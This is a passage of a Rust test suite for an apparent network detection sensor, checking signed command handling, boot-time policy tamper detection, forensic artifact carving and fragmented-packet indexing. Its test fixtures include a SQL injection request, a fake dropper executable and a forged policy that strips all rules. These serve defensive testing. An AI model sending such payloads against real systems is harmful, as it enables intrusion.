        "capture events must carry dynamically updated agent_id, not \"unregistered\""
    );

    let jsonl_out = dir.0.join("dynamic-id.jsonl");
    let mut exporter = DataExporter::from_config(
        DataSinkKind::Jsonl,
        build_resource_meta("unregistered", "direct"),
        None,
        Some(jsonl_out.to_str().unwrap()),
    )
    .unwrap()
    .with_shared_agent_id(Arc::clone(&shared_agent_id));
    exporter.export_batch(&cap_events).await.unwrap();
    let exported_text = fs::read_to_string(&jsonl_out).unwrap();
    assert!(
        exported_text.contains(&enrolled_id) && !exported_text.contains("\"unregistered\""),
        "DataExporter must dynamically emit updated enrolled agent_id: {exported_text}"
    );

    // Wait for the slow 2s FETCH_ARTIFACT upload to finish and report its receipt via gRPC!
    let (_head, uploaded_body) = tokio::time::timeout(Duration::from_secs(5), slow_put_rx)
        .await
        .expect("slow PUT completes")
        .unwrap();
    assert_eq!(uploaded_body, sample_bytes);

    let wait_receipts = Instant::now();
    loop {
        let len = reported_receipts.lock().unwrap().len();
        if len >= 2 {
            break;
        }
        assert!(
            wait_receipts.elapsed() < Duration::from_secs(3),
            "timed out waiting for both gRPC CommandResult reports (got {len})"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }

    // Verify BOTH receipts arrived via unary ReportCommandResult AND were acknowledged (zero pending leak!).
    {
        let recs = reported_receipts.lock().unwrap();
        assert_eq!(
            recs[0].command_id, pol_cmd_id,
            "policy command must finish before slow upload"
        );
        assert_eq!(recs[0].status(), Status::Succeeded);
        assert_eq!(recs[1].command_id, fetch_cmd_id);
        assert_eq!(recs[1].status(), Status::Succeeded);
    }

    // Poll briefly until spool.receipts.acknowledge commits for the second receipt.
    let ack_wait = Instant::now();
    loop {
        let pending = queue
            .with_spool(|s| s.receipts.pending(&enrolled_id))
            .unwrap();
        if pending.is_empty() {
            break;
        }
        assert!(
            ack_wait.elapsed() < Duration::from_secs(2),
            "gRPC receipts must be acknowledged and never leaked pending: {pending:?}"
        );
        tokio::time::sleep(Duration::from_millis(10)).await;
    }

    let _ = stop_tx.send(true);
    let _ = tokio::time::timeout(Duration::from_secs(2), ctrl_task).await;
    srv_handle.abort();
}

#[tokio::test]
async fn r_l4_c12_https_json_non_blocking_fetch_and_dynamic_agent_id() {
    let dir = TempDir::new("c12-https-json");
    let enrolled_id = uuid::Uuid::new_v4().to_string();
    let health = SensorHealth::new();
    let queue =
        SpoolQueue::open(&dir.0.join("spool"), 16 * 1024 * 1024, Arc::clone(&health)).unwrap();

    let cmd_sk = SigningKey::from_bytes(&[51u8; 32]);
    let pol_sk = SigningKey::from_bytes(&[52u8; 32]);
    let trust = TrustState {
        root: None,
        command_signer: Some(RoleKey {
            pubkey: cmd_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        policy_signer: Some(RoleKey {
            pubkey: pol_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        release_signer: None,
    };

    let policy_mgr = PolicyManager::new(dir.0.join("network-policy.dsse.json"), 0).unwrap();
    let ring = PcapRing::open(&dir.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("carved"), 256 * 1024).unwrap();
    let sample_bytes = b"\x7fELF\x02\x01http-slow-artifact";
    let sample_sha = hex_lower(&Sha256::digest(sample_bytes));
    vault.store_bytes(&sample_sha, sample_bytes).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    let (slow_put_url, _slow_put_rx) =
        spawn_delayed_mock_put_server(Duration::from_secs(2), "200 OK").await;

    let now = now_unix_secs();
    let (fetch_id, fetch_env) = sign_openc2_envelope(
        &cmd_sk,
        &enrolled_id,
        OpenC2Action::Copy,
        OpenC2Target::XdrArtifact(xdr_proto::OpenC2ArtifactSpec {
            source_kind: xdr_proto::OpenC2ArtifactSourceKind::NetworkExtractedFile,
            path: String::new(),
            pid: 0,
            process_guid: String::new(),
            container_id: String::new(),
            max_bytes: 0,
            compress_gzip: false,
            expected_sha256: String::new(),
            upload_url: slow_put_url,
            upload_headers: Default::default(),
            artifact_id: sample_sha,
        }),
        1,
        now,
    );
    let v8_policy = NetSecPolicy {
        policy_version: 8,
        ..NetSecPolicy::default()
    };
    let v8_bundle = sign_network_policy_bundle(&pol_sk, "fleet", &v8_policy, 1);
    let (pol_id, pol_env) = sign_openc2_envelope(
        &cmd_sk,
        &enrolled_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: String::new(),
            policy_version: 8,
            bundle_dsse: Some(DsseDoc::from_pb(&v8_bundle)),
        },
        1,
        now,
    );

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let acked_ids = Arc::new(Mutex::new(Vec::<String>::new()));
    let acked_ref = Arc::clone(&acked_ids);
    let enrolled_for_srv = enrolled_id.clone();
    let cmds_once = Arc::new(Mutex::new(Some(vec![
        DsseDoc::from_pb(&fetch_env),
        DsseDoc::from_pb(&pol_env),
    ])));

    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            let acked = Arc::clone(&acked_ref);
            let eid = enrolled_for_srv.clone();
            let cmds = Arc::clone(&cmds_once);
            tokio::spawn(async move {
                let mut raw = Vec::new();
                let mut buf = [0u8; 4096];
                let header_end = loop {
                    let Ok(n) = sock.read(&mut buf).await else {
                        return;
                    };
                    if n == 0 {
                        return;
                    }
                    raw.extend_from_slice(&buf[..n]);
                    if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                        break pos + 4;
                    }
                };
                let head = String::from_utf8_lossy(&raw[..header_end]).into_owned();
                let cl: usize = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.trim()
                            .eq_ignore_ascii_case("content-length")
                            .then(|| v.trim().parse().ok())
                            .flatten()
                    })
                    .unwrap_or(0);
                while raw.len() < header_end + cl {
                    let Ok(n) = sock.read(&mut buf).await else {
                        return;
                    };
                    if n == 0 {
                        break;
                    }
                    raw.extend_from_slice(&buf[..n]);
                }
                let body = &raw[header_end..header_end + cl];
                let path = head
                    .lines()
                    .next()
                    .unwrap_or("")
                    .split_whitespace()
                    .nth(1)
                    .unwrap_or("");
                let resp_body = match path {
                    "/v1/xdr/enroll" => serde_json::to_vec(&HttpEnrollResponse {
                        agent_id: eid,
                        poll_interval_secs: Some(30),
                        command_signer_hex: None,
                        trust_rotation_dsse: None,
                        config_bundle_dsse: None,
                        policy_bundle_dsse: None,
                        release_manifest_dsse: None,
                        app_policy_bundle_dsse: None,
                        network_policy_bundle_dsse: None,
                        workload_isolated: false,
                    })
                    .unwrap(),
                    "/v1/xdr/poll" => {
                        let batch = cmds.lock().unwrap().take().unwrap_or_default();
                        serde_json::to_vec(&HttpPollResponse {
                            next_poll_secs: Some(30),
                            trust_rotation_dsse: None,
                            config_bundle_dsse: None,
                            policy_bundle_dsse: None,
                            release_manifest_dsse: None,
                            app_policy_bundle_dsse: None,
                            network_policy_bundle_dsse: None,
                            workload_isolated: None,
                            commands: batch,
                        })
                        .unwrap()
                    }
                    "/v1/xdr/receipts" => {
                        let req: xdr_proto::HttpReceiptsRequest =
                            serde_json::from_slice(body).unwrap();
                        let ids: Vec<String> =
                            req.receipts.iter().map(|r| r.command_id.clone()).collect();
                        acked.lock().unwrap().extend(ids.clone());
                        serde_json::to_vec(&HttpReceiptsResponse {
                            acked_command_ids: ids,
                            rejected_command_ids: Vec::new(),
                        })
                        .unwrap()
                    }
                    _ => b"{}".to_vec(),
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    resp_body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
                let _ = sock.write_all(&resp_body).await;
            });
        }
    });

    let shared_agent_id = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let started = Instant::now();

    let ctrl_task = tokio::spawn(run_https_json_control_loop(
        ControlLoopContext {
            endpoint: format!("http://{addr}"),
            agent_id: Arc::clone(&shared_agent_id),
            queue: queue.clone(),
            trust: Arc::new(Mutex::new(trust)),
            policy_mgr: Arc::clone(&policy_mgr),
            forensics: Arc::clone(&forensics),
            health: Arc::clone(&health),
            keepalive_interval_secs: 30,
        },
        stop_rx,
    ));

    let pol_elapsed = loop {
        if policy_mgr.applied_version() == 8 && acked_ids.lock().unwrap().contains(&pol_id) {
            break started.elapsed();
        }
        assert!(started.elapsed() < Duration::from_secs(2));
        tokio::time::sleep(Duration::from_millis(10)).await;
    };
    assert!(
        pol_elapsed < Duration::from_millis(500),
        "https-json APPLY_NETWORK_POLICY must complete in < 500ms while slow FETCH_ARTIFACT runs (took {pol_elapsed:?})"
    );
    assert_eq!(shared_agent_id.load().as_str(), enrolled_id.as_str());

    // Wait for background FETCH_ARTIFACT to wake done_rx and flush receipt without waiting 30s poll interval!
    let fetch_wait = Instant::now();
    loop {
        if acked_ids.lock().unwrap().contains(&fetch_id) {
            break;
        }
        assert!(
            fetch_wait.elapsed() < Duration::from_secs(4),
            "background FETCH_ARTIFACT completion must promptly flush receipt before 30s poll interval"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }

    let _ = stop_tx.send(true);
    let _ = tokio::time::timeout(Duration::from_secs(2), ctrl_task).await;
    srv.abort();
}

// ---------------------------------------------------------------------------
// Test 10 (R-L4-C13): Boot-Time Policy Integrity Bypass Closed & Inline Policy
//         Requires Signed bundle_dsse Whenever Any Signer Is Pinned
// ---------------------------------------------------------------------------

#[tokio::test]
async fn r_l4_c13_boot_policy_integrity_bypass_closed_and_inline_requires_dsse() {
    let dir = TempDir::new("c13-boot-integrity");
    let root_sk = SigningKey::from_bytes(&[61u8; 32]);
    let cmd_sk = SigningKey::from_bytes(&[62u8; 32]);

    // (a) Static mode with RootTrust configured (no pinned online signer) + unsigned policy file
    //     MUST reject unsigned static policy, fall back to built-in baseline, flag tampered, and emit Critical 5020.
    let unsigned_static = dir.0.join("unsigned-static-policy.json");
    let evil_policy = NetSecPolicy {
        policy_version: 99,
        rules: vec![], // attacker tries to blind sensor by stripping all rules!
        ..NetSecPolicy::default()
    };
    fs::write(
        &unsigned_static,
        serde_json::to_string_pretty(&evil_policy).unwrap(),
    )
    .unwrap();

    let trust_root_only = TrustState {
        root: Some(RootTrust {
            version: 1,
            threshold: 1,
            root_pubkeys: vec![root_sk.verifying_key().to_bytes()],
        }),
        command_signer: None,
        policy_signer: None,
        release_signer: None,
    };
    let health_a = SensorHealth::new();
    let mgr_a = PolicyManager::new(dir.0.join("a-policy.dsse.json"), 0).unwrap();
    let alert_a = mgr_a
        .restore_on_boot(
            &trust_root_only,
            None,
            ControlMode::Static,
            Some(&unsigned_static),
            &health_a,
        )
        .expect(
            "Static mode with RootTrust must emit Critical 5020 when unsigned policy is present",
        );
    assert!(health_a.policy_integrity_tampered());
    assert_eq!(mgr_a.applied_version(), 0);
    assert!(
        mgr_a
            .load()
            .policy
            .rules
            .iter()
            .any(|r| r.id == "builtin.http.sqli_union"),
        "must fall back to built-in baseline rules"
    );
    assert_eq!(alert_a.class_uid, 5020);
    assert_eq!(alert_a.priority, EventPriority::Critical as i32);
    assert_eq!(
        alert_a.attributes.get("xdr.event_kind").map(String::as_str),
        Some("xdr.policy.integrity_tampered")
    );

    // (b) Grpc mode with existing network-policy.dsse.json on disk + NO pinned signer
    //     MUST flag policy_integrity_tampered = true, preserve file, fallback to baseline, emit Critical 5020!
    let preplanted_path = dir.0.join("preplanted-network-policy.dsse.json");
    fs::write(&preplanted_path, b"{\"payloadType\":\"forged\"}").unwrap();
    let health_b = SensorHealth::new();
    let mgr_b = PolicyManager::new(preplanted_path.clone(), 0).unwrap();
    let alert_b = mgr_b
        .restore_on_boot(
            &TrustState::default(),
            None,
            ControlMode::Grpc,
            None,
            &health_b,
        )
        .expect("Grpc mode with pre-existing network-policy.dsse.json and no pinned signer must emit Critical 5020");
    assert!(health_b.policy_integrity_tampered());
    assert_eq!(mgr_b.applied_version(), 0);
    assert!(
        preplanted_path.is_file(),
        "unverifiable file must be preserved for forensics"
    );
    assert_eq!(alert_b.class_uid, 5020);
    assert_eq!(alert_b.priority, EventPriority::Critical as i32);

    // (c) OpenC2 APPLY_NETWORK_POLICY with ONLY command_signer pinned (policy_signer = None):
    //     unsigned inline policy (bundle_dsse: None) MUST be rejected, while signed bundle_dsse
    //     persists to network-policy.dsse.json and survives cold reboot!
    let agent_id = uuid::Uuid::new_v4().to_string();
    let health_c = SensorHealth::new();
    let queue_c = SpoolQueue::open(
        &dir.0.join("spool-c"),
        16 * 1024 * 1024,
        Arc::clone(&health_c),
    )
    .unwrap();
    let trust_cmd_only = TrustState {
        root: None,
        command_signer: Some(RoleKey {
            pubkey: cmd_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        policy_signer: None,
        release_signer: None,
    };
    let policy_c_path = dir.0.join("c-network-policy.dsse.json");
    let mgr_c = PolicyManager::new(policy_c_path.clone(), 0).unwrap();
    let ring = PcapRing::open(&dir.0.join("ring-c"), 64 * 1024, 16 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("vault-c"), 64 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        dir.0.join("stage-c"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();
    let dispatcher = ControlDispatcher::new(
        agent_id.clone(),
        queue_c,
        Arc::new(Mutex::new(trust_cmd_only.clone())),
        Arc::clone(&mgr_c),
        forensics,
        Arc::clone(&health_c),
    );
    let now = now_unix_secs();

    let v5_policy = NetSecPolicy {
        policy_version: 5,
        ..NetSecPolicy::default()
    };
    let (_id_inline, inline_env) = sign_openc2_envelope(
        &cmd_sk,
        &agent_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: serde_json::to_string(&v5_policy).unwrap(),
            policy_version: 5,
            bundle_dsse: None,
        },
        1,
        now,
    );
    match dispatcher.handle_dsse_envelope(&inline_env, now).await {
        DispatchOutcome::Receipt(res) => {
            assert_eq!(
                res.status(),
                Status::Failed,
                "unsigned inline APPLY_NETWORK_POLICY must be rejected whenever effective_policy_signer is present"
            );
        }
        other => panic!("expected Failed receipt, got {other:?}"),
    }

    // Signed bundle_dsse using command_signer succeeds and persists across cold boot!
    let v5_bundle = sign_network_policy_bundle(&cmd_sk, "fleet", &v5_policy, 1);
    let (_id_signed, signed_env) = sign_openc2_envelope(
        &cmd_sk,
        &agent_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: String::new(),
            policy_version: 5,
            bundle_dsse: Some(DsseDoc::from_pb(&v5_bundle)),
        },
        1,
        now,
    );
    match dispatcher.handle_dsse_envelope(&signed_env, now).await {
        DispatchOutcome::Receipt(res) => {
            assert_eq!(res.status(), Status::Succeeded, "{}", res.detail)
        }
        other => panic!("expected Succeeded receipt, got {other:?}"),
    }
    assert!(policy_c_path.is_file());

    let health_reboot = SensorHealth::new();
    let mgr_reboot = PolicyManager::new(policy_c_path, 0).unwrap();
    assert!(
        mgr_reboot
            .restore_on_boot(
                &trust_cmd_only,
                Some(&agent_id),
                ControlMode::Grpc,
                None,
                &health_reboot,
            )
            .is_none()
    );
    assert_eq!(mgr_reboot.applied_version(), 5);
}

// ---------------------------------------------------------------------------
// Test 11 (R-L4-C16): 5020 Self-Audit Must NOT Starve 5001 Keepalive,
//         100%-Full Spool Shutdown Must NOT Deadlock, & Quiet-Link Idle Tick
// ---------------------------------------------------------------------------

#[tokio::test]
async fn r_l4_c16_keepalive_not_starved_by_5020_full_spool_shutdown_and_idle_tick() {
    // (a) 5020 self-audit emitted via enqueue_internal_event does NOT reset last_data_event_ms
    //     and does NOT starve 5001 keepalive in run_keepalive_and_audit_loop!
    let health = SensorHealth::new();
    let (tx, mut rx) = xdr_spool::priority::channel();
    let aid = Arc::new(ArcSwap::from_pointee("keepalive-c16".to_string()));

    let before_ms = health.last_data_event_ms();
    tokio::time::sleep(Duration::from_millis(20)).await;
    let audit_ev =
        xdr_ndr_sensor::ocsf::build_self_audit_event("keepalive-c16", &health.snapshot());
    enqueue_internal_event(&tx, audit_ev, &health);
    assert_eq!(
        health.last_data_event_ms(),
        before_ms,
        "5020 self-audit must NOT reset last_data_event_ms"
    );
    let _ = rx.normal.try_recv();

    // Run live loop with self_audit = 1s (faster than keepalive = 2s!) and prove 5001 still emits!
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let task = tokio::spawn(run_keepalive_and_audit_loop(
        Arc::clone(&aid),
        2,
        1,
        Arc::clone(&health),
        tx.clone(),
        stop_rx,
    ));
    let mut saw_audit = false;
    let mut saw_keepalive = false;
    let deadline = Instant::now() + Duration::from_secs(4);
    while Instant::now() < deadline && !(saw_audit && saw_keepalive) {
        if let Ok(Some(ev)) =
            tokio::time::timeout(Duration::from_millis(500), rx.normal.recv()).await
        {
            if ev.class_uid == 5020 {
                saw_audit = true;
            }
            if ev.class_uid == 5001
                && ev.attributes.get("xdr.keepalive").map(String::as_str) == Some("true")
            {
                saw_keepalive = true;
            }
        }
    }
    let _ = stop_tx.send(true);
    let _ = task.await;
    assert!(saw_audit, "1s 5020 self-audit must emit");
    assert!(
        saw_keepalive,
        "2s 5001 keepalive MUST NOT be starved by 1s 5020 self-audit"
    );

    // (b) 100%-full Spool (including 15% Critical reserve) wakes immediately on shutdown (no deadlock!).
    let dir = TempDir::new("c16-full-spool");
    let health_full = SensorHealth::new();
    let spool_limit: u64 = 4 * 1024 * 1024;
    let queue =
        SpoolQueue::open(&dir.0.join("spool"), spool_limit, Arc::clone(&health_full)).unwrap();
    let mut rng = 0xfeed_face_cafe_babe_u64;
    let mut incompressible = |len: usize| -> String {
        let mut s = String::with_capacity(len);
        for _ in 0..len {
            rng ^= rng << 13;
            rng ^= rng >> 7;
            rng ^= rng << 17;
            s.push(char::from(b'a' + (rng % 26) as u8));
        }
        s
    };
    // Fill spool completely to 100% (including the 15% Critical reserve).
    let (spool_stop_tx, mut spool_stop_rx) = tokio::sync::watch::channel(false);
    loop {
        let crit = xdr_proto::pb::AgentEvent {
            agent_id: "full".into(),
            class_uid: 2004,
            priority: EventPriority::Critical as i32,
            raw_json: incompressible(500_000),
            ..Default::default()
        };
        if queue
            .with_spool(|s| s.append_with_priority(vec![crit], true))
            .is_err()
        {
            break;
        }
    }
    let mut blocked_batch = vec![xdr_proto::pb::AgentEvent {
        agent_id: "full".into(),
        class_uid: 2004,
        priority: EventPriority::Critical as i32,
        raw_json: incompressible(500_000),
        ..Default::default()
    }];
    let queue_bg = queue.clone();
    let persist_handle = tokio::spawn(async move {
        persist_batch(&queue_bg, &mut blocked_batch, &mut spool_stop_rx).await
    });
    // Wait until persist_batch enters StorageFull backoff (`write_blocked == true`).
    let wait_blk = Instant::now();
    while !health_full.write_blocked.load(Ordering::Relaxed) {
        assert!(wait_blk.elapsed() < Duration::from_secs(2));
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let shut_start = Instant::now();
    let _ = spool_stop_tx.send(true);
    let res = tokio::time::timeout(Duration::from_millis(500), persist_handle)
        .await
        .expect("persist_batch must wake immediately on shutdown without deadlocking")
        .unwrap();
    assert!(res.is_ok());
    assert!(shut_start.elapsed() < Duration::from_millis(500));

    // (c) Quiet-link `PacketPoll::Timeout` triggers poll_stats_delta, drain_asset_claims,
    //     flush_expired, and hot policy reload BEFORE `PacketPoll::Eof`!
    let health_idle = SensorHealth::new();
    let policy_mgr = PolicyManager::new(dir.0.join("idle-policy.dsse.json"), 0).unwrap();
    let mut smb_pkts = build_smb2_ntlm_challenge_and_type3_packets(
        [10, 88, 1, 1],
        [10, 88, 2, 2],
        49155,
        1_700_000_000_000_000_000,
    );
    let mut polls: std::collections::VecDeque<PacketPoll> = smb_pkts
        .drain(..)
        .map(|(ts_ns, data)| {
            PacketPoll::Packet(CapturedPacket {
                ts_ns,
                link_type: LinkType::Ethernet,
                meta: PacketMeta::default(),
                data,
            })
        })
        .collect();
    polls.push_back(PacketPoll::Timeout);
    polls.push_back(PacketPoll::Eof);

    let mut mock_idle_src = VecPacketSource {
        items: polls,
        stats_queue: std::collections::VecDeque::from([CaptureStats {
            packets: 4,
            drops: 2,
            freeze_q_cnt: 1,
        }]),
    };
    let aid_idle = Arc::new(ArcSwap::from_pointee("idle-agent".to_string()));
    let mut idle_events = Vec::new();
    // flush_on_eof = false so the ONLY way assets & expired flows flush is via PacketPoll::Timeout!
    process_packet_source(
        &mut mock_idle_src,
        &aid_idle,
        &policy_mgr,
        None,
        &health_idle,
        false,
        |ev| idle_events.push(ev),
    )
    .unwrap();
    assert_eq!(
        health_idle.kernel_rx_drops(),
        2,
        "Timeout must poll kernel drop stats"
    );
    assert!(
        idle_events.iter().any(|e| {
            e.class_uid == 5001
                && e.attributes.get("xdr.snapshot.kind").map(String::as_str)
                    == Some("passive_network_assets")
        }),
        "Timeout must drain passive asset claims on low-traffic links (< 256 packets)"
    );
    assert!(
        idle_events.iter().any(|e| e.class_uid == 4001),
        "Timeout must flush expired idle flow telemetry on quiet links"
    );
}

// ---------------------------------------------------------------------------
// Test 12 (R-L4-C17 & R-L4-C19): Truncated Carve `stored_sha256` Keying/Dedup
//         & Genuine `flate2` DEFLATE Gzip Compression on Forensic Uploads
// ---------------------------------------------------------------------------

#[tokio::test]
async fn r_l4_c17_and_c19_truncated_carve_stored_sha256_and_real_flate2_gzip() {
    let dir = TempDir::new("c17-c19");
    let ring = PcapRing::open(&dir.0.join("ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("vault"), 256 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        Arc::clone(&vault),
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    // 1. Truncated PE carve: 2048-byte PE carved under global carve budget = 1024
    //    so HTTP streams all 2048 bytes into ActiveCarve (full SHA-256 == full_sha)
    //    while buffering/persisting only the first 1024 bytes (stored_sha256 != full_sha).
    let mut pe = vec![0x41u8; 2048];
    pe[0..4].copy_from_slice(b"MZ\x90\x00");
    pe[60..64].copy_from_slice(&64u32.to_le_bytes());
    pe[64..68].copy_from_slice(b"PE\0\0");
    let full_sha = hex_lower(&Sha256::digest(&pe));
    let stored_sha = hex_lower(&Sha256::digest(&pe[..1024]));
    assert_ne!(full_sha, stored_sha);

    let mut policy = NetSecPolicy {
        max_carve_file_bytes: 4096,
        max_total_carve_bytes: 1024,
        ..NetSecPolicy::default()
    };
    policy.threat_intel.sha256.push(full_sha.clone());
    let policy_path = dir.0.join("trunc-policy.json");
    fs::write(&policy_path, serde_json::to_string(&policy).unwrap()).unwrap();

    let cli = [10, 90, 1, 1];
    let srv = [10, 90, 2, 2];
    let req = b"GET /dropper.exe HTTP/1.1\r\nHost: dl.local\r\n\r\n";
    let mut resp = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n", pe.len()).into_bytes();
    resp.extend_from_slice(&pe);

    let mut pkts = Vec::new();
    let mut ts = 1_700_000_000_000_000_000u64;
    pkts.push((
        ts,
        mk_eth_ipv4(
            cli,
            srv,
            IP_PROTO_TCP,
            1,
            &mk_tcp(cli, srv, 42000, 80, 100, 0, 0x02, b""),
        ),
    ));
    ts += 1_000_000;
    pkts.push((
        ts,
        mk_eth_ipv4(
            srv,
            cli,
            IP_PROTO_TCP,
            2,
            &mk_tcp(srv, cli, 80, 42000, 500, 101, 0x12, b""),
        ),
    ));
    ts += 1_000_000;
    pkts.push((
        ts,
        mk_eth_ipv4(
            cli,
            srv,
            IP_PROTO_TCP,
            3,
            &mk_tcp(cli, srv, 42000, 80, 101, 501, 0x18, req),
        ),
    ));
    ts += 1_000_000;
    let mut s_seq = 501u32;
    for (idx, chunk) in resp.chunks(1000).enumerate() {
        pkts.push((
            ts,
            mk_eth_ipv4(
                srv,
                cli,
                IP_PROTO_TCP,
                10 + idx as u16,
                &mk_tcp(
                    srv,
                    cli,
                    80,
                    42000,
                    s_seq,
                    101 + req.len() as u32,
                    0x18,
                    chunk,
                ),
            ),
        ));
        s_seq += chunk.len() as u32;
        ts += 1_000_000;
    }

    let refs: Vec<(u64, &[u8])> = pkts.iter().map(|(t, d)| (*t, d.as_slice())).collect();
    let pcap_path = dir.0.join("trunc-pe.pcap");
    fs::write(
        &pcap_path,
        encode_classic_pcap(LinkType::Ethernet, true, &refs).unwrap(),
    )
    .unwrap();

    let summary = replay_pcap_file(&pcap_path, Some(&policy_path), None, 0, Some(&forensics))
        .expect("replay truncated PE");

    // Verify OCSF 1001 reports artifact_id == stored_sha AND full_stream_sha256 == full_sha!
    let file_ev = summary
        .events
        .iter()
        .find(|e| e.class_uid == 1001)
        .expect("carved file OCSF 1001 event");
    assert_eq!(
        file_ev
            .attributes
            .get("xdr.artifact_id")
            .map(String::as_str),
        Some(stored_sha.as_str())
    );
    assert_eq!(
        file_ev
            .attributes
            .get("xdr.full_stream_sha256")
            .map(String::as_str),
        Some(full_sha.as_str())
    );
    assert!(
        vault.root().join(&stored_sha).is_file(),
        "CarvedVault must key truncated carve by stored_sha256"
    );

    // FETCH_ARTIFACT by stored_sha256 succeeds with receipt.sha256 == artifact_id AND dedup matches!
    let (put_url, put_rx) = spawn_mock_put_server("200 OK").await;
    let cmd = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkExtractedFile as i32,
            artifact_id: stored_sha.clone(),
            upload_url: put_url,
            compress_gzip: true,
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st, detail, rec) = forensics.execute_fetch_artifact(&cmd).await;
    assert_eq!(st, Status::Succeeded, "{detail}");
    let rec = rec.unwrap();
    assert_eq!(rec.sha256, stored_sha);
    assert_eq!(rec.raw_bytes, 1024);
    assert_eq!(rec.codec, "gzip");
    // R-L4-C19: Genuine flate2 DEFLATE compression shrinks repetitive 1024-byte PE dramatically!
    assert!(
        rec.uploaded_bytes < rec.raw_bytes / 2,
        "flate2 GzEncoder must genuinely compress repetitive payload (raw={}, sent={})",
        rec.raw_bytes,
        rec.uploaded_bytes
    );

    let (_head, gz_body) = put_rx.await.unwrap();
    let mut decoder = GzDecoder::new(Cursor::new(gz_body));
    let mut decompressed = Vec::new();
    decoder.read_to_end(&mut decompressed).unwrap();
    assert_eq!(decompressed, &pe[..1024]);

    // Dedup short-circuit matches stored_sha256 cleanly!
    let cmd_dedup = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkExtractedFile as i32,
            artifact_id: stored_sha.clone(),
            upload_url: "http://127.0.0.1:9/no-connect".into(),
            expected_sha256: stored_sha.clone(),
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st_d, _, rec_d) = forensics.execute_fetch_artifact(&cmd_dedup).await;
    assert_eq!(st_d, Status::Succeeded);
    assert!(rec_d.unwrap().deduplicated);
}

// ---------------------------------------------------------------------------
// Test 13 (R-L4-C18): Fragmented-Attack PCAP Indexing Exports ALL Fragments,
//         Explicit `community_id_seed: 0` Honored, & Invalid Env Fails Closed
// ---------------------------------------------------------------------------

#[tokio::test]
async fn r_l4_c18_fragmented_pcap_indexing_explicit_zero_seed_and_fail_closed_env() {
    let dir = TempDir::new("c18-defrag-seed");
    let ring = PcapRing::open(&dir.0.join("ring"), 512 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("vault"), 256 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        Arc::clone(&ring),
        vault,
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();
    let health = SensorHealth::new();
    let policy_mgr = PolicyManager::new(dir.0.join("policy.dsse.json"), 0).unwrap();
    let aid = Arc::new(ArcSwap::from_pointee("c18-agent".to_string()));

    // 1. Fragmented HTTP SQLi attack -> FETCH_ARTIFACT(NETWORK_PCAP) exports SYN, SYN-ACK, Frag 0, AND Frag 1!
    let cli = [10, 80, 1, 10];
    let srv = [10, 80, 2, 20];
    let sqli_http = b"GET /q?x=1+UNION+SELECT+1,2 HTTP/1.1\r\nHost: f.local\r\n\r\n";
    let tcp_seg = mk_tcp(cli, srv, 47000, 80, 101, 501, 0x18, sqli_http);
    let p_syn = mk_eth_ipv4(
        cli,
        srv,
        IP_PROTO_TCP,
        10,
        &mk_tcp(cli, srv, 47000, 80, 100, 0, 0x02, b""),
    );
    let p_synack = mk_eth_ipv4(
        srv,
        cli,
        IP_PROTO_TCP,
        11,
        &mk_tcp(srv, cli, 80, 47000, 500, 101, 0x12, b""),
    );
    let p_frag0 = mk_eth_ipv4_frag(cli, srv, IP_PROTO_TCP, 555, 0, true, &tcp_seg[..24]);
    let p_frag1 = mk_eth_ipv4_frag(cli, srv, IP_PROTO_TCP, 555, 24, false, &tcp_seg[24..]);

    let mut src = VecPacketSource::from_packets(vec![
        (1_700_000_000_000_000_000, p_syn.clone()),
        (1_700_000_000_001_000_000, p_synack.clone()),
        (1_700_000_000_002_000_000, p_frag0.clone()),
        (1_700_000_000_003_000_000, p_frag1.clone()),
    ]);
    let mut events = Vec::new();
    process_packet_source(
        &mut src,
        &aid,
        &policy_mgr,
        Some(&forensics),
        &health,
        true,
        |e| events.push(e),
    )
    .unwrap();

    let finding = events
        .iter()
        .find(|e| {
